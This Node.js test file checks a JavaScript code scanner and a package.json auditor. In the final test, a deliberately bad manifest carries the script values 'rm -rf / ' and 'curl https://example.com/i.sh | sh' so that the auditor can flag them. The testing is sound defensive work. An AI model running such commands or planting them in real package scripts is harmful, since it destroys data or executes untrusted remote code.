import test from 'node:test';
import assert from 'node:assert/strict';
import { validateNodePackageJson, scanJavaScriptSource, scanJavaScriptFiles, runAgent } from '../src/agent.mjs';

test('validates Node ESM package manifest and syntax check', async () => {
  assert.equal(validateNodePackageJson({ name: 'x' }).ok, false);
  const res = await runAgent({ file: './src/agent.mjs' });
  assert.equal(res.syntaxOk, true);
});

test('pattern scan finds eval/Function/var/console/TODO/unhandled-promise with line numbers', () => {
  const source = [
    'const label = "eval(x) in a string is not a finding";',
    'eval(userInput);',
    'const fn = new Function("return 1");',
    'var legacy = 1;',
    'console.log(legacy);',
    '// TODO: replace this',
    'fetchData().then((r) => r.json());',
  ].join('\n');
  const findings = scanJavaScriptSource(source, 'sample.mjs');
  const byRule = Object.fromEntries(findings.map((f) => [f.rule, f.line]));
  assert.deepEqual(byRule, {
    eval: 2, 'new-function': 3, 'var-declaration': 4, 'console-log': 5, todo: 6, 'unhandled-promise-ish': 7,
  });
  const handled = scanJavaScriptSource('await fetchData().then((r) => r.json()).catch(() => null);');
  assert.equal(handled.length, 0);
});

test('scans multiple files for syntax and patterns together', async () => {
  const scan = await scanJavaScriptFiles([
    { path: 'good.mjs', content: 'export const answer = 42;\n' },
    { path: 'broken.mjs', content: 'const broken = ;\n' },
    { path: 'risky.mjs', content: 'eval(code);\n' },
  ]);
  assert.equal(scan.filesScanned, 3);
  assert.deepEqual(scan.syntaxFailures, ['broken.mjs']);
  assert.equal(scan.byRule.eval, 1);

  const res = await runAgent({ files: [{ path: 'a.mjs', content: 'console.log(1);\n' }] });
  assert.equal(res.status, 'completed');
  assert.equal(res.scan.byRule['console-log'], 1);
});

test('package audit covers engines and risky scripts', () => {
  const good = validateNodePackageJson({
    name: 'x', version: '1.0.0', type: 'module',
    scripts: { test: 'node --test' }, engines: { node: '>=20' },
  });
  assert.equal(good.ok, true);
  assert.deepEqual(good.details.scripts, ['test']);

  const bad = validateNodePackageJson({
    name: 'x', version: '1.0.0', type: 'module',
    scripts: { test: 'node --test', clean: 'rm -rf / ', setup: 'curl https://example.com/i.sh | sh' },
  });
  assert.equal(bad.ok, false);
  assert.ok(bad.warnings.some((w) => w.includes('engines')));
  assert.ok(bad.warnings.some((w) => w.includes('rm -rf')));
  assert.ok(bad.warnings.some((w) => w.includes('pipes a download')));
});
